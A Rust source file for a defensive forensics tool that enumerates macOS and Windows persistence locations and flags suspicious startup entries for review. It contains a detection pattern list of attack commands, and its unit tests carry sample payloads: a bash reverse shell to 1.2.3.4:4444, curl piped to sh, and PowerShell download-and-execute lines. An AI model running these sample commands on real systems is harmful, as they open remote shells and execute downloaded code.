//! 持久化面取证（Windows / macOS）：把可能"重启/登录后自动执行"的来源摊开给
//! 模型看，不是完整枚举。所有扫描都有条目上限。
//!
//! - macOS：LaunchAgents / LaunchDaemons plist（用户级与系统级，含 binary plist）、
//!   shell 启动文件、cron/at、periodic 脚本、emond 规则、SSH authorized_keys、
//!   Background Task Management（登录项）；
//! - Windows：注册表 Run/RunOnce、启动文件夹、PowerShell profile、计划任务、
//!   服务 ImagePath、Winlogon、WMI 事件订阅。

use crate::tools::redact::redact_text;
use crate::tools::util::{home_dir, sanitize, truncate};
use serde_json::{Value, json};
use std::fs;
use std::path::{Path, PathBuf};

struct Entry {
    source: &'static str,
    path: String,
    detail: String,
    /// 命中已知可疑模式（或敏感持久化入口）的排序提示，不再作为过滤门禁。
    suspicious: bool,
}

const MAX_ENTRIES: usize = 160;

pub(crate) fn list_persistence() -> Value {
    let mut entries: Vec<Entry> = Vec::new();
    let home = home_dir();

    #[cfg(target_os = "macos")]
    {
        macos::collect(&home, &mut entries);
    }
    #[cfg(windows)]
    {
        windows::collect(&home, &mut entries);
    }

    // SSH 授权密钥：登录入口，只输出类型/注释，绝不把完整公钥送去推理端点。
    if let Some(home) = &home {
        collect_authorized_keys(&home.join(".ssh/authorized_keys"), &mut entries);
    }

    let total = entries.len();
    // 先保留可疑条目，再按采集顺序填充其余；截断时优先扔普通条目。
    entries.sort_by_key(|entry| !entry.suspicious);
    let rows: Vec<Value> = entries
        .into_iter()
        .take(MAX_ENTRIES)
        .map(|entry| {
            json!({
                "source": entry.source,
                "path": entry.path,
                "suspicious": entry.suspicious,
                "detail": truncate(&sanitize(&redact_text(&entry.detail)), 500),
            })
        })
        .collect();
    json!({ "total": total, "returned": rows.len(), "truncated": total > rows.len(), "entries": rows })
}

fn full(out: &[Entry]) -> bool {
    out.len() >= MAX_ENTRIES
}

/// 统一归一化后再做模式匹配：去引号/反引号/^（`cu""rl` 之类的拆分绕过），
/// 小写、压缩空白。
fn normalize_for_match(line: &str) -> String {
    let mut out = String::new();
    let mut pending_space = false;
    for ch in line.chars() {
        match ch {
            '"' | '\'' | '`' | '^' => continue,
            c if c.is_whitespace() => {
                if !out.is_empty() {
                    pending_space = true;
                }
            }
            other => {
                if pending_space {
                    out.push(' ');
                    pending_space = false;
                }
                for lower in other.to_lowercase() {
                    out.push(lower);
                }
            }
        }
    }
    out
}

fn is_suspicious_line(line: &str) -> bool {
    const PATTERNS: &[&str] = &[
        "curl ",
        "wget ",
        "base64 -d",
        "base64 --decode",
        "base64 decode",
        "eval ",
        "eval(",
        "iex ",
        "iex(",
        "invoke-expression",
        "invoke-webrequest",
        "downloadstring",
        "downloadfile",
        "frombase64string",
        "-encodedcommand",
        " -enc ",
        "/dev/tcp/",
        "nc -e",
        "ncat -e",
        "socat",
        "chmod +x",
        "chmod 777",
        "python -c",
        "python3 -c",
        "perl -e",
        "ruby -e",
        "php -r",
        "bash -i",
        "sh -i",
        "bash -c",
        "sh -c",
        "xmrig",
        "minerd",
        "nohup ",
        "systemd-run",
        "openssl enc",
        "history -c",
        "unset histfile",
        "crontab -",
        "powershell -enc",
        "powershell -w hidden",
        "-windowstyle hidden",
        "certutil",
        "bitsadmin ",
        "mshta ",
        "regsvr32 ",
        "rundll32 ",
        "wmic ",
        "schtasks /create",
        "sc create",
        "| sh",
        "| bash",
    ];
    let lower = normalize_for_match(line);
    PATTERNS.iter().any(|pattern| lower.contains(pattern))
        || lower.contains("ld_preload")
        || lower.contains("dyld_insert_libraries")
        || lower.contains("launchctl load")
        || lower.contains("launchctl bootstrap")
        || lower.contains("osascript ")
        || lower.contains("sc.exe create")
        || lower.contains("net user ")
        || lower.contains("net localgroup administrators")
}

/// 是否为需要交给模型判断的有效行（跳过注释与无信息的 XML 结构/布尔标签）。
fn meaningful_line(trimmed: &str) -> bool {
    if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with("<?xml") {
        return false;
    }
    // 单行 XML 元素：文本内容既无路径分隔符也无空白（如 <Enabled>true</Enabled>）
    // 时只是结构噪声；含路径或命令内容（<Command>C:\x.exe</Command>）仍保留。
    if trimmed.starts_with('<') && trimmed.ends_with('>') {
        if let Some(open_end) = trimmed.find('>') {
            let rest = &trimmed[open_end + 1..];
            match rest.find("</") {
                Some(close) => {
                    let inner = &rest[..close];
                    if inner.len() <= 24
                        && !inner.contains(['/', '\\', ' ', '\t', ';', '=', '|', '&'])
                    {
                        return false;
                    }
                }
                None => return false,
            }
        }
    }
    true
}

/// 收集持久化文件里的所有有效行：不再用静态子串丢弃"不像恶意"的行（那是
/// 攻击者可轻易绕过的预过滤），只把命中 `is_suspicious_line` 的条目标成
/// `suspicious` 以便排序靠前、避免截断时被挤掉。
fn collect_suspicious_lines(path: &Path, source: &'static str, out: &mut Vec<Entry>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    for line in text.lines() {
        if full(out) {
            return;
        }
        let trimmed = line.trim();
        if !meaningful_line(trimmed) {
            continue;
        }
        let suspicious = is_suspicious_line(trimmed);
        out.push(Entry {
            source,
            path: path.display().to_string(),
            detail: truncate(trimmed, 400),
            suspicious,
        });
    }
}

/// 目录里每个文件的全部有效行（不再区分 suspicious/all，统一排序）。
#[cfg_attr(windows, allow(dead_code))]
fn collect_dir_lines(dir: &Path, source: &'static str, out: &mut Vec<Entry>) {
    let Ok(list) = fs::read_dir(dir) else {
        return;
    };
    let mut files: Vec<PathBuf> = list
        .filter_map(Result::ok)
        .map(|entry| entry.path())
        .filter(|path| path.is_file())
        .collect();
    files.sort();
    for path in files {
        if full(out) {
            return;
        }
        collect_suspicious_lines(&path, source, out);
    }
}

fn collect_authorized_keys(path: &Path, out: &mut Vec<Entry>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    for (index, line) in text.lines().enumerate() {
        if full(out) {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let kind = trimmed.split_whitespace().next().unwrap_or("key");
        let comment = trimmed.split_whitespace().nth(2).unwrap_or("");
        out.push(Entry {
            source: "ssh-authorized-keys",
            path: format!("{}:{}", path.display(), index + 1),
            detail: format!("{kind} {comment}"),
            suspicious: false,
        });
    }
}

/// 读取 plist 文本：binary plist（`bplist00`）在 macOS 上通过系统 `plutil`
/// 转成 XML；其它平台或转换失败返回 None。
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn read_plist_text(path: &Path) -> Option<String> {
    let bytes = fs::read(path).ok()?;
    if bytes.starts_with(b"bplist") {
        #[cfg(target_os = "macos")]
        {
            let output = std::process::Command::new("plutil")
                .args(["-convert", "xml1", "-o", "-"])
                .arg(path)
                .output()
                .ok()?;
            if output.status.success() {
                return Some(String::from_utf8_lossy(&output.stdout).to_string());
            }
        }
        return None;
    }
    Some(String::from_utf8_lossy(&bytes).to_string())
}

#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn decode_xml_entities(raw: &str) -> String {
    raw.replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
        .replace("&amp;", "&")
}

/// 从 plist XML 文本提取 `Program` / `ProgramArguments` 里的字符串值。
/// 不依赖换行排版：minified XML 与普通 XML 都能解析；遇到下一个 `<key>`
/// 或文档结束即停止，避免把其它键的字符串算进来。
#[allow(dead_code)]
pub(crate) fn plist_programs(text: &str) -> Vec<String> {
    let mut programs = Vec::new();
    let mut cursor = 0usize;
    while let Some(rel_start) = text[cursor..].find("<key>") {
        let key_start = cursor + rel_start;
        let Some(rel_end) = text[key_start..].find("</key>") else {
            break;
        };
        let key_end = key_start + rel_end;
        let key = text[key_start + "<key>".len()..key_end].trim();
        let value_start = key_end + "</key>".len();
        if key == "Program" || key == "ProgramArguments" {
            let value_end = text[value_start..]
                .find("<key>")
                .map(|index| value_start + index)
                .unwrap_or(text.len());
            let mut segment = &text[value_start..value_end];
            while let Some(rel) = segment.find("<string>") {
                let inner_start = rel + "<string>".len();
                let Some(inner_end_rel) = segment[inner_start..].find("</string>") else {
                    break;
                };
                let inner_end = inner_start + inner_end_rel;
                let value = decode_xml_entities(segment[inner_start..inner_end].trim());
                if !value.is_empty() && !programs.iter().any(|item| item == &value) {
                    programs.push(truncate(&value, 300));
                }
                if programs.len() >= 6 {
                    return programs;
                }
                segment = &segment[inner_end + "</string>".len()..];
            }
        }
        cursor = value_start;
        if cursor >= text.len() {
            break;
        }
    }
    programs
}

#[cfg(target_os = "macos")]
mod macos {
    use super::*;

    pub(super) fn collect(home: &Option<PathBuf>, out: &mut Vec<Entry>) {
        // 用户级优先：条目上限有限，先覆盖用户自己的持久化面。
        if let Some(home) = home {
            collect_plists(&home.join("Library/LaunchAgents"), "launchd-agent-user", out);
        }
        collect_plists(Path::new("/Library/LaunchAgents"), "launchd-agent", out);
        collect_plists(Path::new("/Library/LaunchDaemons"), "launchd-daemon", out);
        collect_plists(
            Path::new("/System/Library/LaunchAgents"),
            "launchd-system-agent",
            out,
        );
        collect_plists(
            Path::new("/System/Library/LaunchDaemons"),
            "launchd-system-daemon",
            out,
        );
        collect_plists(Path::new("/etc/emond.d/rules"), "emond-rule", out);

        // shell 启动文件：只回传命中可疑模式的行。
        let mut shell_files: Vec<PathBuf> = vec![
            PathBuf::from("/etc/profile"),
            PathBuf::from("/etc/zshrc"),
            PathBuf::from("/etc/zprofile"),
            PathBuf::from("/etc/bashrc"),
        ];
        if let Some(home) = home {
            for name in [
                ".zshrc",
                ".zprofile",
                ".zshenv",
                ".zlogin",
                ".bashrc",
                ".bash_profile",
                ".bash_login",
                ".profile",
                ".login",
            ] {
                shell_files.push(home.join(name));
            }
        }
        for path in shell_files {
            if full(out) {
                return;
            }
            collect_suspicious_lines(&path, "shell-startup", out);
        }

        // cron / at：这些位置本身就是持久化入口，逐行摊开交给模型判断。
        collect_suspicious_lines(Path::new("/etc/crontab"), "cron", out);
        for dir in [
            "/etc/cron.d",
            "/usr/lib/cron/tabs",
            "/var/at/tabs",
            "/private/var/at/tabs",
        ] {
            collect_dir_lines(Path::new(dir), "cron", out);
        }

        // periodic 脚本：只回传可疑行。
        collect_tree_suspicious(Path::new("/etc/periodic"), "periodic", out, 2);

        // 登录项（Background Task Management）：用 plutil -p 提取可读路径。
        if let Some(home) = home {
            collect_background_items(
                &home.join(
                    "Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm",
                ),
                out,
            );
        }
    }

    fn collect_plists(dir: &Path, source: &'static str, out: &mut Vec<Entry>) {
        let Ok(list) = fs::read_dir(dir) else {
            return;
        };
        let mut paths: Vec<PathBuf> = list
            .filter_map(Result::ok)
            .map(|entry| entry.path())
            .filter(|path| path.extension().and_then(|e| e.to_str()) == Some("plist"))
            .collect();
        paths.sort();
        for path in paths {
            if full(out) {
                return;
            }
            let Some(text) = read_plist_text(&path) else {
                continue;
            };
            let programs = plist_programs(&text);
            if programs.is_empty() {
                continue;
            }
            out.push(Entry {
                source,
                path: path.display().to_string(),
                detail: programs.join(" | "),
                suspicious: programs.iter().any(|program| is_suspicious_line(program)),
            });
        }
    }

    fn collect_tree_suspicious(
        root: &Path,
        source: &'static str,
        out: &mut Vec<Entry>,
        depth: usize,
    ) {
        let Ok(list) = fs::read_dir(root) else {
            return;
        };
        let mut paths: Vec<PathBuf> = list
            .filter_map(Result::ok)
            .map(|entry| entry.path())
            .collect();
        paths.sort();
        for path in paths {
            if full(out) {
                return;
            }
            if path.is_dir() {
                if depth > 0 {
                    collect_tree_suspicious(&path, source, out, depth - 1);
                }
            } else if path.is_file() {
                collect_suspicious_lines(&path, source, out);
            }
        }
    }

    fn collect_background_items(path: &Path, out: &mut Vec<Entry>) {
        if !path.is_file() || full(out) {
            return;
        }
        let Ok(output) = std::process::Command::new("plutil")
            .args(["-p"])
            .arg(path)
            .output()
        else {
            return;
        };
        if !output.status.success() {
            return;
        }
        let text = String::from_utf8_lossy(&output.stdout);
        let mut seen: Vec<String> = Vec::new();
        for line in text.lines() {
            for segment in line.split('"') {
                let value = segment.trim();
                if value.starts_with('/') && !seen.iter().any(|item| item == value) {
                    seen.push(value.to_string());
                    out.push(Entry {
                        source: "login-item",
                        path: path.display().to_string(),
                        detail: truncate(value, 400),
                        suspicious: is_suspicious_line(value),
                    });
                    if full(out) || seen.len() >= 20 {
                        return;
                    }
                }
            }
        }
    }
}

#[cfg(windows)]
mod windows {
    use super::*;

    pub(super) fn collect(home: &Option<PathBuf>, out: &mut Vec<Entry>) {
        for key in [
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
            r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run",
            r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce",
        ] {
            collect_run_key(key, out);
            if full(out) {
                return;
            }
        }

        // 启动文件夹：用户级 + 所有用户。
        if let Some(appdata) = std::env::var_os("APPDATA").filter(|v| !v.is_empty()) {
            collect_startup_folder(
                &PathBuf::from(appdata)
                    .join(r"Microsoft\Windows\Start Menu\Programs\Startup"),
                "startup-folder-user",
                out,
            );
        }
        if let Some(programdata) = std::env::var_os("PROGRAMDATA").filter(|v| !v.is_empty()) {
            collect_startup_folder(
                &PathBuf::from(programdata)
                    .join(r"Microsoft\Windows\Start Menu\Programs\StartUp"),
                "startup-folder-common",
                out,
            );
        }

        // PowerShell profile 中的可疑行。
        if let Some(home) = home {
            for profile in [
                home.join(r"Documents\PowerShell\profile.ps1"),
                home.join(r"Documents\WindowsPowerShell\profile.ps1"),
            ] {
                collect_suspicious_lines(&profile, "powershell-profile", out);
            }
        }

        // 计划任务：任务 XML 文件里只回传可疑命令行行。
        if let Some(windir) = std::env::var_os("WINDIR").filter(|v| !v.is_empty()) {
            collect_task_tree(&PathBuf::from(windir).join(r"System32\Tasks"), out, 3);
        }
        collect_winlogon(out);
        collect_services(out);
        collect_wmi_subscriptions(out);
    }

    fn collect_run_key(key: &str, out: &mut Vec<Entry>) {
        for (name, value_type, data) in query_reg_values(key) {
            if full(out) {
                return;
            }
            if !value_type.to_ascii_uppercase().starts_with("REG_") {
                continue;
            }
            out.push(Entry {
                source: "registry-run",
                path: format!("{key}\\{name}"),
                detail: truncate(data.trim(), 400),
                suspicious: is_suspicious_line(&data) || path_looks_user_writable(&data),
            });
        }
    }

    fn query_reg_values(key: &str) -> Vec<(String, String, String)> {
        let Ok(output) = std::process::Command::new("reg")
            .args(["query", key])
            .output()
        else {
            return Vec::new();
        };
        if !output.status.success() {
            return Vec::new();
        }
        let text = String::from_utf8_lossy(&output.stdout);
        parse_reg_values(&text)
    }

    /// 解析 `reg query` 输出行：`    ValueName    REG_SZ    Data`。
    fn parse_reg_values(text: &str) -> Vec<(String, String, String)> {
        let mut values = Vec::new();
        for line in text.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with("HKEY") {
                continue;
            }
            let Some(idx) = line.find("    REG_") else {
                continue;
            };
            let name = line[..idx].trim();
            let rest = &line[idx + 4..];
            let Some((value_type, data)) = rest.split_once("    ") else {
                continue;
            };
            values.push((
                name.to_string(),
                value_type.trim().to_string(),
                data.to_string(),
            ));
        }
        values
    }

    fn collect_startup_folder(dir: &Path, source: &'static str, out: &mut Vec<Entry>) {
        let Ok(list) = fs::read_dir(dir) else {
            return;
        };
        let mut paths: Vec<PathBuf> = list
            .filter_map(Result::ok)
            .map(|entry| entry.path())
            .filter(|path| !path.is_dir())
            .collect();
        paths.sort();
        for path in paths {
            if full(out) {
                return;
            }
            out.push(Entry {
                source,
                path: path.display().to_string(),
                detail: format!(
                    "startup item: {}",
                    path.file_name()
                        .map(|name| name.to_string_lossy().to_string())
                        .unwrap_or_default()
                ),
                suspicious: false,
            });
        }
    }

    fn path_looks_user_writable(text: &str) -> bool {
        let lower = text.to_ascii_lowercase().replace('/', "\\");
        [
            "\\appdata\\",
            "\\temp\\",
            "\\users\\public\\",
            "\\downloads\\",
            "\\desktop\\",
        ]
        .iter()
        .any(|fragment| lower.contains(fragment))
    }

    fn collect_task_tree(dir: &Path, out: &mut Vec<Entry>, depth: usize) {
        let Ok(list) = fs::read_dir(dir) else {
            return;
        };
        let mut paths: Vec<PathBuf> = list
            .filter_map(Result::ok)
            .map(|entry| entry.path())
            .collect();
        paths.sort();
        for path in paths {
            if full(out) {
                return;
            }
            if path.is_dir() {
                if depth > 0 {
                    collect_task_tree(&path, out, depth - 1);
                }
            } else if path.is_file() {
                collect_suspicious_lines(&path, "scheduled-task", out);
            }
        }
    }

    fn collect_winlogon(out: &mut Vec<Entry>) {
        for (name, _value_type, data) in query_reg_values(
            r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
        ) {
            if full(out) {
                return;
            }
            if name.eq_ignore_ascii_case("Shell") || name.eq_ignore_ascii_case("Userinit") {
                out.push(Entry {
                    source: "winlogon",
                    path: format!(
                        r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\{name}"
                    ),
                    detail: truncate(&data, 400),
                    suspicious: false,
                });
            }
        }
    }

    fn collect_services(out: &mut Vec<Entry>) {
        let Ok(output) = std::process::Command::new("reg")
            .args([
                "query",
                r"HKLM\SYSTEM\CurrentControlSet\Services",
                "/s",
                "/v",
                "ImagePath",
            ])
            .output()
        else {
            return;
        };
        if !output.status.success() {
            return;
        }
        let text = String::from_utf8_lossy(&output.stdout);
        let mut current_key = String::new();
        for line in text.lines() {
            if full(out) {
                return;
            }
            let trimmed = line.trim();
            if trimmed.starts_with("HKEY_") {
                current_key = trimmed.to_string();
                continue;
            }
            let Some(rest) = line.split("    REG_").nth(1) else {
                continue;
            };
            let Some((_value_type, data)) = rest.split_once("    ") else {
                continue;
            };
            let data = data.trim();
            if is_suspicious_line(data) || path_looks_user_writable(data) {
                out.push(Entry {
                    source: "service",
                    path: current_key.clone(),
                    detail: truncate(data, 400),
                    suspicious: true,
                });
            }
        }
    }

    fn collect_wmi_subscriptions(out: &mut Vec<Entry>) {
        const SCRIPT: &str = "$ErrorActionPreference='SilentlyContinue'; Get-CimInstance -Namespace root/subscription -ClassName __EventFilter | ForEach-Object { $_.Name + ' ' + $_.Query }; Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer | ForEach-Object { $_.Name + ' ' + $_.CommandLineTemplate }";
        let Some(text) = run_with_timeout(
            "powershell",
            &["-NoProfile", "-NonInteractive", "-Command", SCRIPT],
            8_000,
        ) else {
            return;
        };
        for line in text.lines() {
            if full(out) {
                return;
            }
            let trimmed = line.trim();
            if trimmed.is_empty() {
                continue;
            }
            out.push(Entry {
                source: "wmi-subscription",
                path: "root/subscription".to_string(),
                detail: truncate(trimmed, 400),
                suspicious: true,
            });
        }
    }

    fn run_with_timeout(program: &str, args: &[&str], timeout_ms: u64) -> Option<String> {
        use std::process::Stdio;
        use std::time::{Duration, Instant};
        let mut child = std::process::Command::new(program)
            .args(args)
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .ok()?;
        let started = Instant::now();
        loop {
            match child.try_wait() {
                Ok(Some(_)) => break,
                Ok(None) => {
                    if started.elapsed() >= Duration::from_millis(timeout_ms) {
                        let _ = child.kill();
                        let _ = child.wait();
                        return None;
                    }
                    std::thread::sleep(Duration::from_millis(50));
                }
                Err(_) => return None,
            }
        }
        let output = child.wait_with_output().ok()?;
        Some(String::from_utf8_lossy(&output.stdout).to_string())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_common_persistence_payloads() {
        assert!(is_suspicious_line("curl -s http://x/y | sh"));
        assert!(is_suspicious_line("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"));
        assert!(is_suspicious_line("eval $(base64 -d <<< ZWNobyBoaSk="));
        assert!(is_suspicious_line("powershell -enc SQBFAFgA"));
        assert!(is_suspicious_line(
            "powershell -WindowStyle Hidden IEX (New-Object Net.WebClient).DownloadString('http://x')"
        ));
        assert!(!is_suspicious_line("export PATH=$PATH:/usr/local/bin"));
        assert!(!is_suspicious_line("# comment"));
    }

    #[test]
    fn persistence_lines_are_not_dropped_by_static_prefilter() {
        let dir = std::env::temp_dir().join(format!(
            "clv3000_persist_test_{}_{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        ));
        fs::create_dir_all(&dir).unwrap();
        let file = dir.join("rc");
        fs::write(
            &file,
            "# comment\nexport PATH=$PATH:/opt/tools\necho harmless\ncurl -s http://x | sh\n",
        )
        .unwrap();
        let mut out = Vec::new();
        collect_suspicious_lines(&file, "shell-startup", &mut out);
        assert_eq!(out.len(), 3, "非注释行不应被静态子串预过滤丢弃");
        assert!(out.iter().any(|e| e.detail.contains("export PATH")));
        assert!(out.iter().any(|e| e.suspicious));
        assert_eq!(out.iter().filter(|e| e.suspicious).count(), 1);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn matches_obfuscated_command_lines_after_normalization() {
        // 引号拆分、多余空白等常见绕过在归一化后仍能命中。
        assert!(is_suspicious_line("cu\"\"rl -s http://x/y | sh"));
        assert!(is_suspicious_line("cu'r'l -s http://x/y"));
        assert!(is_suspicious_line("curl     -s http://x/y"));
        assert!(is_suspicious_line(
            "CertUtil.exe -urlcache -split -f http://x/a.exe a.exe"
        ));
        assert!(is_suspicious_line(
            "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')"
        ));
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn extracts_program_from_plist_text() {
        let plist = r#"<?xml version="1.0"?><plist version="1.0"><dict>
    <key>Label</key><string>com.example.agent</string>
    <key>ProgramArguments</key>
    <array>
        <string>/tmp/evil.sh</string>
        <string>--run</string>
    </array>
    <key>RunAtLoad</key><true/>
</dict></plist>"#;
        let programs = plist_programs(plist);
        assert_eq!(
            programs,
            vec!["/tmp/evil.sh".to_string(), "--run".to_string()]
        );
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn parses_minified_plist_and_entities() {
        let plist = r#"<dict><key>ProgramArguments</key><array><string>/tmp/a&amp;b.sh</string><string>-x</string></array><key>Program</key><string>/usr/bin/open</string></dict>"#;
        assert_eq!(
            plist_programs(plist),
            vec![
                "/tmp/a&b.sh".to_string(),
                "-x".to_string(),
                "/usr/bin/open".to_string()
            ]
        );
    }
}
